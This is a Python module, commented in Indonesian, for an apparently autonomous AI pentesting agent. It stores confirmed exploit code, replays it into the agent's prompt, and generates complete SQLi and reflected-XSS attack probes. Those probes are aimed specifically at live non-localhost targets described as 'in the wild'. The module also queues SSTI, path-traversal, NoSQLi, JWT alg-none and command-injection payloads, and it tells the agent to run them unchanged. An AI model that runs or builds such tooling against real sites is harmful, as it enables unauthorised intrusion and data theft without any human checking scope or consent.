# -*- coding: utf-8 -*-
"""BANK-PENGALAMAN: AI nyipta bug/tool baru DARI PENGALAMAN (bug+tool lama yg kebukti).
Bukan dari nol (mentok 7B/32B), tapi rakit-ulang+mutasi dari bahan pengalaman -> Level 1 yg benar.
By-evidence: cuma exploit dgn artefak NYATA yg masuk bank. Recall = match sederhana (ringan, no-dep)."""
import os, json, re, time, hashlib

BANK_PATH = os.environ.get("EXP_BANK", "/home/ubuntu/experience_bank.json")
try:
    import recon_arsenal as _ARS
except Exception:
    _ARS = None



def _target_kind(target):
    """Klasifikasi kasar target -> buat match recall."""
    t = str(target).lower()
    # SSTI-KIND + path-traversal (xvwa)
    if "ssti" in t or "template" in t:
        return "ssti-param"
    # NEWCLASS-KIND: kelas baru dicek DULU sebelum aturan generik (:8080/cmdi, /users/v1/rest-api)
    if "reflected_xss" in t or "xss" in t:
        return "xss-reflected"
    if "/graphql" in t:
        return "graphql-introspect"
    if "/register" in t:
        return "mass-assign-register"
    if ("/fi/" in t or "/fi?" in t) and ":8086" in t:
        return "path-traversal-param"
    if "/fi/" in t or "/fi?" in t or "page=" in t or "include" in t:
        return "lfi-param"
    # SQLI-ORDER-FIX: cek SQLi dulu (DVWA :8080/sqli jangan ketangkep cmdi :8080)
    if "sqli_blind" in t or "blind" in t:
        return "sqli-blind"
    if "/sqli" in t or "item=" in t or ("id=" in t and ":8080" in t):
        return "sqli-union-param"
    # DIVERS-PATCH: bedain cmdi-POST-auth (DVWA /exec :8080, butuh login+token) vs cmdi-GET (xvwa /cmdi)
    if "/exec" in t or ":8080" in t:
        return "cmd-injection-post-auth"
    if "/cmdi" in t or "cmd" in t:
        return "cmd-injection-get"
    if "_debug" in t:
        return "debug-endpoint-leak"
    if ":8888" in t or "crapi" in t:
        return "rest-api-jwt-bola"
    # BOLA-KIND: endpoint ganti-password / resource user-lain = broken object auth (chaining)
    if "/password" in t or "/email" in t:
        return "rest-api-bola"
    if "/users/v1" in t or "/graphql" in t or "/api/" in t:
        return "rest-api"
    if "sqli" in t or "id=" in t or "item=" in t:
        return "sqli-param"
    if "login" in t:
        return "auth-login"
    return "generic-web"


def exp_load():
    try:
        with open(BANK_PATH) as f:
            return json.load(f)
    except Exception:
        return []


def _save_all(entries):
    tmp = BANK_PATH + ".tmp"
    with open(tmp, "w") as f:
        json.dump(entries, f, indent=1)
    os.replace(tmp, BANK_PATH)


def _tech_fingerprint(code, vuln_class):
    """#4 Vul-RAG: 'fingerprint' teknik = kata-kunci stabil dari kode+kelas, buat match kemiripan lintas target_kind."""
    c = (code or "").lower()
    toks = set()
    for kw, tag in [("sleep(", "time-blind"), ("pg_sleep", "time-blind"), ("waitfor", "time-blind"),
                    ("and '1'='1", "boolean-diff"), ("$ne", "nosql-op"), ("etc/passwd", "path-traversal"),
                    ("{{7*7}}", "ssti"), ("__proto__", "proto-pollution"), ("alg':'none", "jwt-none"),
                    ("alg\":\"none", "jwt-none"), ("__schema", "graphql-introspect"), ("onerror=", "xss"),
                    ("onload=", "xss"), ("alert(", "xss"), ("$(", "cmdi"), (";id", "cmdi"), ("| id", "cmdi"),
                    ("requests.post", "http-post"), ("requests.get", "http-get"), ("authorization", "auth-header")]:
        if kw in c:
            toks.add(tag)
    if vuln_class:
        toks.add(vuln_class.split("-")[0])
    return sorted(toks)


def exp_save(vuln_class, target_kind, technique, code, artefact_kind):
    """Simpan 1 pengalaman yg KEBUKTI. Dedup by (vuln_class+technique hash). Return True kalau baru."""
    code = (code or "")[:1500]
    technique = (technique or "")[:200]
    sig = hashlib.md5(("%s|%s|%s" % (vuln_class, target_kind, technique)).encode()).hexdigest()[:12]
    entries = exp_load()
    if any(e.get("sig") == sig for e in entries):
        return False  # udah ada, skip
    entries.append({
        "sig": sig, "vuln_class": vuln_class, "target_kind": target_kind,
        "technique": technique, "code": code, "artefact_kind": artefact_kind,
        # #4 variant-RAG: tech_fingerprint + description (buat recall by-kemiripan, bukan cuma target_kind)
        "tech_fingerprint": _tech_fingerprint(code, vuln_class),
        "description": ("%s via %s (%s)" % (vuln_class, technique[:80], artefact_kind)),
        "ts": time.strftime("%Y-%m-%d %H:%M:%S"),
    })
    _save_all(entries)
    return True


def exp_recall(target, vuln_hint=None, k=3):
    """Ambil k pengalaman paling relevan (match sederhana: target_kind + vuln_hint).
    Skor: +3 punya KODE exploit nyata (prioritas, jgn ketimbun recon), +2 target_kind sama,
    +1 vuln_class match hint, +0.5 keyword cocok. Recon dpt skor lebih rendah (jembatan, bukan senjata).
    Terbaru menang kalau seri."""
    entries = exp_load()
    if not entries:
        return []
    tk = _target_kind(target)
    th = str(target).lower()
    scored = []
    for e in entries:
        s = 0.0
        code = e.get("code", "") or ""
        vc = e.get("vuln_class", "") or ""
        is_recon = vc.startswith("recon-")
        has_code = ("import " in code) or ("requests." in code)
        if has_code:
            s += 3.0   # exploit kebukti berkode = PALING berharga, jgn kalah sama recon/deteksi
        if e.get("target_kind") == tk:
            s += 2.0
        if vuln_hint and vuln_hint in vc:
            s += 1.0
        if vc and vc in th:
            s += 0.5
        # #4 variant-RAG: kemiripan tech_fingerprint ke hint/target (nangkep teknik sama walau target_kind beda)
        fp = e.get("tech_fingerprint") or []
        if vuln_hint:
            hint_l = str(vuln_hint).lower()
            if any(tag in hint_l or hint_l in tag for tag in fp):
                s += 1.5
        # keyword deskripsi cocok ke target
        desc = (e.get("description") or "").lower()
        if desc and any(w in th for w in desc.split() if len(w) > 4):
            s += 0.3
        if is_recon:
            s -= 1.0   # recon = jembatan, bukan senjata; biar nggak nenggelamin exploit nyata
        scored.append((s, e))
    scored.sort(key=lambda x: (x[0], x[1].get("ts", "")), reverse=True)
    # ambil yg skor > 0 (ada relevansi), max k
    out = [e for s, e in scored if s > 0][:k]
    return out


# ---- EKSTRAK pengalaman dari history episode (buat PANEN) ----
def harvest_from_history(target, history, custom_evidence_fn, flag_fn):
    """Kalau episode punya bukti nyata dari run_code / rantai tool -> ekstrak pengalaman.
    Return list entry tersimpan (yg baru). custom_evidence_fn & flag_fn dari harness."""
    saved = []
    tk = _target_kind(target)
    # 1) run_code yg berhasil (custom_exploit_confirmed)
    for h in history:
        if h.get("tool") != "run_code":
            continue
        res = str(h.get("result", ""))
        if '"custom_exploit_confirmed": true' in res or '"custom_exploit_confirmed":true' in res:
            code = (h.get("args") or {}).get("code", "")
            # tebak artefak kind dari result
            ak = "unknown"
            for k in ("os_cmd_output", "jwt_token", "leaked_creds", "passwd_file"):
                if k in res:
                    ak = k; break
            # vuln_class dari target_kind
            vc = {"cmd-injection-get": "cmdi", "cmd-injection-post-auth": "cmdi", "debug-endpoint-leak": "idor-leak",
                  "rest-api-jwt-bola": "jwt-bola", "rest-api": "idor",
                  "sqli-param": "sqli", "auth-login": "auth"}.get(tk, "custom")
            tech = _summarize_code(code)
            if exp_save(vc, tk, tech, code, ak):
                saved.append((vc, tech))
    # 2) rantai tool yg hasilkan broken_object_auth (chaining) -> simpan sbg pengalaman langkah
    allres = " ".join(str(h.get("result", "")) for h in history)
    if '"broken_object_auth_confirmed": true' in allres or '"broken_object_auth_confirmed":true' in allres:
        steps = [(h.get("tool"), (h.get("args") or {})) for h in history if h.get("tool")]
        tech = "chain: " + " -> ".join(t for t, _ in steps if t)[:180]
        code = json.dumps(steps)[:1500]
        if exp_save("chain-bola", tk, tech, code, "broken_object_auth"):
            saved.append(("chain-bola", tech))
    return saved


def _summarize_code(code):
    """Ringkas kode exploit jadi 1 kalimat teknik (buat technique field + recall display)."""
    c = (code or "").lower()
    bits = []
    if "requests.get" in c: bits.append("GET")
    if "requests.post" in c: bits.append("POST")
    if "jwt" in c: bits.append("JWT-forge")
    if "; id" in c or ";id" in c or "$(id)" in c or "| id" in c: bits.append("cmd-inject ;id")
    if "_debug" in c: bits.append("/_debug leak")
    if "for " in c and "range" in c: bits.append("id-loop")
    if "uid=" in c: bits.append("parse uid=")
    m = re.search(r'params=\{"([^"]+)"', code or "")
    if m: bits.append("param '%s'" % m.group(1))
    return ", ".join(bits) or "custom exploit"


def experience_prompt(target, history, flag_fn):
    """Suntik PENGALAMAN relevan (TERMASUK kode yg berhasil) ke prompt.
    Framing: TERAPKAN pengalaman; kalau target beda, ADAPTASI. Bukan 'jangan copy' (itu bikin model ngehindar
    solusi yg bener buat target sama). Return string buat nudge. Kosong kalau udah ada flag / bank kosong-relevan."""
    if flag_fn(history):
        return ""
    recalled_all = exp_recall(target, k=6)
    if not recalled_all:
        return ""  # bank belum punya pengalaman relevan -> biar seeder yg jalan (bootstrap)
    # RECON-BRIDGE: pisah pengalaman RECON (deteksi tech) dari EXPLOIT. Recon = jembatan:
    # tunjukin tech yg terdeteksi di target -> arahkan model pilih exploit yg cocok buat tech itu.
    # Recall luas (k=6) lalu bagi: 2 EXPLOIT teratas (senjata) + 2 RECON teratas (jembatan).
    recon_entries = [e for e in recalled_all if str(e.get("vuln_class", "")).startswith("recon-")][:2]
    recalled = [e for e in recalled_all if not str(e.get("vuln_class", "")).startswith("recon-")][:2]
    # DETEKSI BANK-COCOK: ada exploit recall yg target_kind-nya PERSIS sama target sekarang?
    # Kalau NGGAK (semua resep dari target LAIN), jgn tempelin mentah -> recon live dulu + adaptasi tech.
    tk_now0 = _target_kind(target)
    has_exact_exploit = any(e.get("target_kind") == tk_now0 for e in recalled)
    # recon LIVE: udah recon target ini (header/body) di history?
    did_live_recon = any(h.get("tool") in ("get_headers", "get_body_summary", "probe_path")
                         for h in (history or []))
    asing_warn = ""
    if recalled and not has_exact_exploit:
        asing_warn = ("\n[ASING] WARNING: the proven exploits below are from a DIFFERENT target/stack, "
                      "NOT this exact one. Do NOT paste them as-is — they will likely fail here. "
                      + ("FIRST recon THIS live target (get_headers, get_body_summary) to learn its real "
                         "tech/endpoints/auth, " if not did_live_recon else "")
                      + "then ADAPT the technique to what THIS target actually exposes (its params, "
                        "its auth flow, its tech). Reason from THIS target's recon, not from memory.\n")
    recon_bridge = ""
    if recon_entries:
        techs = []
        for e in recon_entries:
            t = e.get("technique", "") or ""
            # ambil bagian "runs/exposes: X" dari technique recon
            if "runs/exposes:" in t:
                techs.append(t.split("runs/exposes:", 1)[1].strip()[:60])
            else:
                techs.append(t[:50])
        recon_bridge = ("\n[RECON] This target was detected running/exposing: " + "; ".join(techs) +
                        "\nUse that to CHOOSE the exploit that fits this tech/stack before trying it.\n")
    if not recalled:
        # cuma punya recon, belum ada exploit relevan -> kasih recon-bridge + biar seeder isi exploit
        return recon_bridge if recon_bridge else ""
    # DIVERS-PATCH: tampilkan KODE dari SEMUA pengalaman recalled (pola beragam GET & POST), bukan top-1.
    # Pengalaman persis-cocok (target_kind sama) = pakai apa adanya; pengalaman beda = bahan adaptasi.
    tk_now = _target_kind(target)
    code_entries = [e for e in recalled if ("import " in (e.get("code") or "") or "requests." in (e.get("code") or ""))]
    lines = []
    for i, e in enumerate(recalled, 1):
        lines.append("  %d) [%s, %s] %s -> %s" % (
            i, e.get("vuln_class"), e.get("target_kind"), e.get("technique"), e.get("artefact_kind")))
    body = "\n".join(lines)
    out = ("\n\n[EXPERIENCE] You solved SIMILAR targets before. Past exploits that WORKED:\n" + body + "\n")
    out += recon_bridge
    out += asing_warn
    if code_entries:
        exact = [e for e in code_entries if e.get("target_kind") == tk_now]
        tried = any(h.get("tool") == "run_code" for h in history)
        if exact and not tried:
            # ada pengalaman PERSIS cocok -> pakai apa adanya dulu
            code = exact[0].get("code", "")
            out += ("One past exploit MATCHES this target kind exactly. RUN it with run_code AS-IS first "
                    "(same param, method, path, auth flow). Do NOT change anything yet:\n"
                    "```\n" + code[:1100] + "\n```\n"
                    "A real printed artefact (uid=/JWT/leaked creds) = custom_exploit_confirmed.")
        else:
            # TIDAK ada yg persis cocok (atau udah nyoba & gagal) -> ADAPTASI dari pola beragam.
            # Tunjukin SEMUA kode supaya model bisa gabung dimensi (mis. param dari satu, login+POST dari lain).
            blk = ""
            for i, e in enumerate(code_entries[:2], 1):
                blk += ("\n--- proven exploit #%d [%s] ---\n```\n%s\n```\n" % (
                    i, e.get("target_kind"), (e.get("code") or "")[:1000]))
            out += ("None of these matches THIS target exactly, so you must ADAPT. Study the proven exploits below. "
                    "This target may need a DIFFERENT method/auth than some of them (e.g. POST + login + user_token "
                    "instead of a plain GET). COMBINE the right pieces: take the login/POST/token flow from the exploit "
                    "that used it, and the injection param/payload that fits THIS endpoint. Write run_code that reaches "
                    "a real artefact (uid=/JWT/leaked creds). 'vulnerable' proves NOTHING." + blk)
    else:
        out += ("Reproduce these proven steps with the right tools; chain them to reach the artefact. "
                "A real flag = confirmed.")
    return out

# flag true di result -> (vuln_class) utk panen resep preset
_FLAG_VCLASS = {
    "cmd_injection_confirmed": "cmdi", "sql_error_signature": "sqli", "sqli_dump_confirmed": "sqli",
    "sql_time_blind_confirmed": "sqli-blind", "xss_unescaped_confirmed": "xss",
    "idor_confirmed": "idor", "broken_object_auth_confirmed": "bola",
    "info_leak_confirmed": "info-leak", "jwt_weak_confirmed": "jwt",
    "mass_assignment_confirmed": "mass-assignment", "open_redirect_confirmed": "open-redirect",
    "auth_bypass_confirmed": "auth-bypass", "graphql_introspection_open": "graphql-leak",
}


def harvest_presets(target, history):
    """Panen RESEP dari preset tool yg kebukti (flag true). AI keliling lab -> bank keisi sendiri.
    Return list (vuln_class, tool) yg baru disimpan. Cuma yg ada flag true (by-evidence)."""
    saved = []
    tk = _target_kind(target)
    for h in history:
        tool = h.get("tool")
        if not tool or tool == "run_code":
            continue  # run_code udah dihandle harvest_from_history
        res = str(h.get("result", "")).lower()
        args = h.get("args") or {}
        # cari flag true di result
        hit = None
        for flag, vc in _FLAG_VCLASS.items():
            if ('"%s": true' % flag) in res or ('"%s":true' % flag) in res:
                hit = (flag, vc); break
        if not hit:
            continue
        flag, vc = hit
        # resep = tool + args (payload/param/url) yg sukses -> reusable sbg langkah
        import json as _j
        recipe = _j.dumps({"tool": tool, "args": args, "flag": flag}, ensure_ascii=False)[:1500]
        tech = "preset %s %s -> %s" % (tool, _j.dumps({k: args[k] for k in list(args)[:3]}, ensure_ascii=False)[:120], flag)
        if exp_save(vc, tk, tech, recipe, "preset_" + flag):
            saved.append((vc, tool))
    return saved


# ================= SEEDER WEB-LIVE GENERIK (tech-agnostic) =================
import urllib.parse as _up


def _params_from_html(html):
    """Ekstrak nama param dari HTML: <input name=>, <a href=?x=>, <form action=?x=>, <select/textarea name=>.
    Ini kunci biar AI nembak param NYATA target (mis. category/searchTerm), bukan nebak."""
    if not html:
        return []
    out = []
    # input/select/textarea name="..." ATAU name=... (tanpa quote)
    for m in re.finditer(r'<(?:input|select|textarea|button)\b[^>]*\bname\s*=\s*(?:["\']([^"\']+)["\']|([^\s>"\']+))', html, re.I):
        out.append(m.group(1) or m.group(2))
    # query param dari href/action: ?x=..&y=.. (dgn/tanpa quote)
    for m in re.finditer(r'(?:href|action)\s*=\s*["\']?[^"\'\s>]*\?([^"\'\s>#]+)', html, re.I):
        for k, _ in _up.parse_qsl(m.group(1)):
            out.append(k)
    return out


def _params_from(target, history):
    """Kumpulin nama param dari URL target + PARSE HTML target (form/href) + yg AI temuin di history.
    PARSE-FORM penting: target asing sering taruh bug di param yg cuma keliatan dari form/link (mis.
    ginandjuice category/searchTerm), bukan param yg ditebak. Prioritas: URL > HTML-parse > history > tebakan."""
    params = []
    try:
        q = _up.urlparse(str(target)).query
        params += [k for k, _ in _up.parse_qsl(q)]
    except Exception:
        pass
    # PARSE dari hasil recon di history: (a) get_body_summary JSON (input_names/internal_links),
    # (b) HTML mentah (form/href). get_body_summary udah ekstrak rapi -> prioritas.
    for h in (history or []):
        res = str(h.get("result", ""))
        # (a) JSON summary: input_names + param dari internal_links/links
        try:
            obj = json.loads(res)
            for k in ("input_names", "params", "query_params"):
                v = obj.get(k)
                if isinstance(v, list):
                    params += [x for x in v if isinstance(x, str) and x.lower() != "csrf"]
            for k in ("internal_links", "links", "endpoints"):
                v = obj.get(k)
                if isinstance(v, list):
                    for ln in v:
                        q = _up.urlparse(str(ln)).query
                        params += [kk for kk, _ in _up.parse_qsl(q)]
        except Exception:
            pass
        # (b) HTML mentah
        if "<" in res and ">" in res:
            params += _params_from_html(res)
    # param yg kesebut di history (args probe)
    for h in (history or []):
        a = h.get("args") or {}
        for key in ("param", "name", "field"):
            if isinstance(a.get(key), str):
                params.append(a[key])
    # dedup jaga urutan
    seen = set(); out = []
    for p in params:
        if p and p not in seen:
            seen.add(p); out.append(p)
    return out or ["id", "q", "search", "productId", "name"]  # tebakan umum kalau kosong



def _arjun_block(target, history):
    """#1 ARJUN: kalau param dikit/ragu, sodorin kode discovery param tersembunyi dulu."""
    if _ARS is None:
        return ""
    params = _params_from(target, history)
    # kalau cuma tebakan default (nggak ada recon nyata) ATAU param <=2 -> discovery dulu
    default_guess = params == ["id", "q", "search", "productId", "name"]
    did_arjun = any("PARAM_FOUND=" in str(h.get("result", "")) for h in (history or []))
    if did_arjun or (not default_guess and len(params) > 2):
        return ""
    extra = [p for p in params if p not in ("id", "q", "search", "productId", "name")]
    code = _ARS.arjun_code(_u_base(target), extra)
    return ("\n\n[RECON-ARJUN] Few/guessed params. FIRST discover hidden params. "
            "COPY into run_code and RUN AS-IS; each PARAM_FOUND= is a real parameter to attack next:\n"
            "```\n" + code + "```\n")

def _u_base(target):
    import urllib.parse as _up2
    t = str(target)
    return _up2.urljoin(t, _up2.urlparse(t).path) or t

def _extended_arsenal_block(target, history):
    """#2 SEEDER 8-KELAS BARU: sodorin arsenal lanjutan kalau SQLi/XSS dasar belum hit.
    Satu kelas per giliran biar fokus (urut by-value). Kode lengkap, AI tinggal RUN."""
    if _ARS is None:
        return ""
    params = _params_from(target, history)
    base = _u_base(target)
    allres = " ".join(str(h.get("result", "")) for h in (history or []))
    # kelas yg UDAH dicoba (marker muncul di history) -> skip, maju ke berikutnya
    order = [
        ("ssti", "SSTI_CONFIRMED", lambda: _ARS.ssti_code(base, params[:5])),
        ("time_sqli", "SQLI_TIME_BLIND", lambda: _ARS.time_blind_sqli_code(base, params[:4])),
        ("path", "PATH_TRAVERSAL", lambda: _ARS.path_traversal_code(base, params[:5])),
        ("nosqli", "NOSQLI_BOOLEAN", lambda: _ARS.nosqli_code(base, params[:4])),
        ("xss_attr", "XSS_REFLECTED_RAW", lambda: _ARS.xss_attribute_code(base, params[:5])),
        ("graphql", "GRAPHQL_INTROSPECTION_OPEN", lambda: _ARS.graphql_code(base)),
        ("proto", "PROTO_POLLUTION_REFLECTED", lambda: _ARS.proto_pollution_code(base, params[:4])),
        ("jwt", "JWT_ALG_NONE_ACCEPTED", lambda: _ARS.jwt_code(base)),
    ]
    tried_tags = [tag for _, tag, _ in order if ("_tried_" + tag) in allres or tag in allres]
    for name, tag, gen in order:
        marker_tried = ("[ARSENAL:%s]" % name) in allres
        if marker_tried or tag in allres:
            continue
        code = gen()
        return ("\n\n[ARSENAL:%s] Basic SQLi/XSS gave nothing. Try %s next. "
                "COPY into run_code and RUN AS-IS (don't rewrite). "
                "A printed %s = real artefact = confirmed:\n```\n%s```\n"
                % (name, name.upper(), tag, code))
    return ""


def seeder_live(target, history, flag_fn):
    """SEEDER WEB-LIVE GENERIK: KODE LENGKAP siap-pakai (bukan skeleton yg AI lengkapi) buat target ASING.
    PELAJARAN: AI 7B galak di kandang krn ada kode contoh tinggal tiru; di alam liar ngarang kode panjang
    -> SALAH KETIK (SyntaxError kurung/quote) -> gagal walau ide bener. FIX: kasih kode UTUH, AI tinggal
    RUN via run_code (nggak ngarang -> nggak salah ketik). Param dari recon live. By-evidence tetap.
    Nyala kalau: belum ada flag, http(s), BUKAN localhost (lab lokal dihandle _exploit_seeder spesifik)."""
    if flag_fn(history):
        return ""
    t = str(target)
    if not t.startswith("http") or "localhost" in t or "127.0.0.1" in t:
        return ""
    params = _params_from(target, history)
    base = _up.urljoin(t, _up.urlparse(t).path) or t
    plist = repr(params[:5])

    # KODE LENGKAP: uji SQLi(error + boolean-DIFF triplet) + XSS(svg + JS-breakout) semua param. AI tinggal RUN.
    # Metode dari recon ginandjuice: SQLi "diam" (no error, 500 generik) -> boolean diferensial;
    # XSS kadang cuma lewat breakout string-JS (backslash), bukan <svg> polos.
    code = (
        "import requests\n"
        "u = %r\n"
        "params = %s\n"
        "SIG = ['sql syntax','sqlstate','odbc','ora-','mysql_fetch','unclosed quotation','psql','sqlite','syntax error']\n"
        "MARK = 'zqxJ9k'\n"
        "hit = False\n"
        "for p in params:\n"
        "    try:\n"
        "        # 1) SQLi error-based\n"
        "        err = requests.get(u, params={p: \"1'\\\"\"}, timeout=8).text\n"
        "        if any(x in err.lower() for x in SIG):\n"
        "            print('SQLI_ERROR param=%%s sig=%%s' %% (p, [x for x in SIG if x in err.lower()])); hit=True; continue\n"
        "        # 2) SQLi boolean-DIFF (true vs false, pakai comment -- -) -> nangkep SQLi 'diam'\n"
        "        base_r = requests.get(u, params={p: '1'}, timeout=8)\n"
        "        t = requests.get(u, params={p: \"1' AND '1'='1\"}, timeout=8).text\n"
        "        f = requests.get(u, params={p: \"1' AND '1'='2\"}, timeout=8).text\n"
        "        if abs(len(t) - len(f)) > 40 and abs(len(t) - len(base_r.text)) < abs(len(t) - len(f)):\n"
        "            print('SQLI_BOOLEAN param=%%s true_len=%%d false_len=%%d' %% (p, len(t), len(f))); hit=True; continue\n"
        "        # 3) XSS: coba svg polos DAN breakout string-JS (backslash)\n"
        "        for pay, tag in [(MARK+'<svg/onload=1>', MARK+'<svg/onload=1>'),\n"
        "                         ('\\\\'+chr(39)+';'+MARK+'alert(1)//', chr(39)+';'+MARK+'alert(1)//')]:\n"
        "            xr = requests.get(u, params={p: pay}, timeout=8).text\n"
        "            if tag in xr:\n"
        "                print('XSS_REFLECTED_RAW param=%%s ctx=%%s' %% (p, 'js-breakout' if 'alert' in tag else 'html')); hit=True; break\n"
        "    except Exception as e:\n"
        "        print('err', p, type(e).__name__)\n"
        "if not hit:\n"
        "    print('no sqli/xss signal on any param')\n"
    ) % (base, plist)

    s = ("\n\n[SEEDER-LIVE] Unknown live target. Below is a COMPLETE, ready-to-run exploit probe "
         "(SQLi error+boolean + reflected XSS) over the real params from recon. "
         "COPY it into run_code and RUN it AS-IS — do NOT rewrite it (avoid syntax slips). "
         "A printed SQLI_ERROR / SQLI_BOOLEAN / XSS_REFLECTED_RAW is a real artefact = confirmed. "
         "'vulnerable' alone proves NOTHING.\n```\n" + code + "```\n")
    did_code = any(h.get("tool") == "run_code" for h in (history or []))
    if did_code:
        s += ("[SEEDER-LIVE+] Last run_code had no artefact. RUN the exact block above (don't modify it); "
              "if a param name was wrong, swap in a real one from recon and run again.\n")
    # #1 Arjun param-discovery (kalau param dikit) + #2 arsenal 8-kelas lanjutan
    try:
        s = _arjun_block(target, history) + s
    except Exception:
        pass
    try:
        s += _extended_arsenal_block(target, history)
    except Exception:
        pass
    return s
